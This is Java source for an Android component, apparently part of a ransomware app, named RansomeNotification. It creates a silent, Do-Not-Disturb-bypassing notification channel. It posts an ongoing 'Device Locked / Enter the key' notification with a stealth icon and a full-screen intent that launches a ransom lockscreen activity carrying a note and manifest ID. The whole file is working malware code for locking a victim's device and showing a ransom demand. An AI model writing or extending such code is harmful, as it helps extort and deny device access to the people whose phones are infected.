package com.fason.app.engine.ransome;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.os.Build;

import androidx.core.app.NotificationCompat;

import com.fason.app.R;

public final class RansomeNotification {
    private static final String CHANNEL_ID = "ransome_lock";
    private static final int NOTIF_ID = 0x7A21;

    private RansomeNotification() {}

    public static void ensureChannel(Context ctx) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return;
        NotificationManager nm = ctx.getSystemService(NotificationManager.class);
        if (nm == null) return;
        if (nm.getNotificationChannel(CHANNEL_ID) != null) return;
        NotificationChannel ch =
                new NotificationChannel(
                        CHANNEL_ID, "Ransome Lock", NotificationManager.IMPORTANCE_HIGH);
        ch.setDescription("Ransome lockdown overlay");
        ch.setShowBadge(false);
        ch.setSound(null, null);
        ch.enableLights(false);
        ch.enableVibration(false);
        ch.setBypassDnd(true);
        ch.setLockscreenVisibility(Notification.VISIBILITY_PUBLIC);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            ch.setAllowBubbles(false);
        }
        nm.createNotificationChannel(ch);
    }

    public static void post(Context ctx, String note, String manifestId) {
        if (ctx == null) return;
        ensureChannel(ctx);
        try {
            Intent i = new Intent(ctx, RansomeLockscreenActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);
            if (note != null) i.putExtra(RansomeLockscreenActivity.EXTRA_NOTE, note);
            if (manifestId != null)
                i.putExtra(RansomeLockscreenActivity.EXTRA_MANIFEST_ID, manifestId);
            int flags =
                    PendingIntent.FLAG_UPDATE_CURRENT
                            | (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                                    ? PendingIntent.FLAG_IMMUTABLE
                                    : 0);
            PendingIntent pi = PendingIntent.getActivity(ctx, NOTIF_ID, i, flags);
            Notification n =
                    new NotificationCompat.Builder(ctx, CHANNEL_ID)
                            .setSmallIcon(R.drawable.ic_notif_stealth)
                            .setContentTitle("Device Locked")
                            .setContentText(
                                    note == null || note.isEmpty() ? "Enter the key" : note)
                            .setOngoing(true)
                            .setSilent(true)
                            .setOnlyAlertOnce(true)
                            .setLocalOnly(true)
                            .setPriority(NotificationCompat.PRIORITY_MAX)
                            .setVisibility(NotificationCompat.VISIBILITY_PUBLIC)
                            .setShowWhen(false)
                            .setCategory(NotificationCompat.CATEGORY_CALL)
                            .setFullScreenIntent(pi, true)
                            .build();
            NotificationManager nm = ctx.getSystemService(NotificationManager.class);
            if (nm != null) nm.notify(NOTIF_ID, n);
        } catch (Throwable ignored) {
        }
    }

    public static void cancel(Context ctx) {
        if (ctx == null) return;
        try {
            NotificationManager nm = ctx.getSystemService(NotificationManager.class);
            if (nm != null) nm.cancel(NOTIF_ID);
        } catch (Throwable ignored) {
        }
    }
}
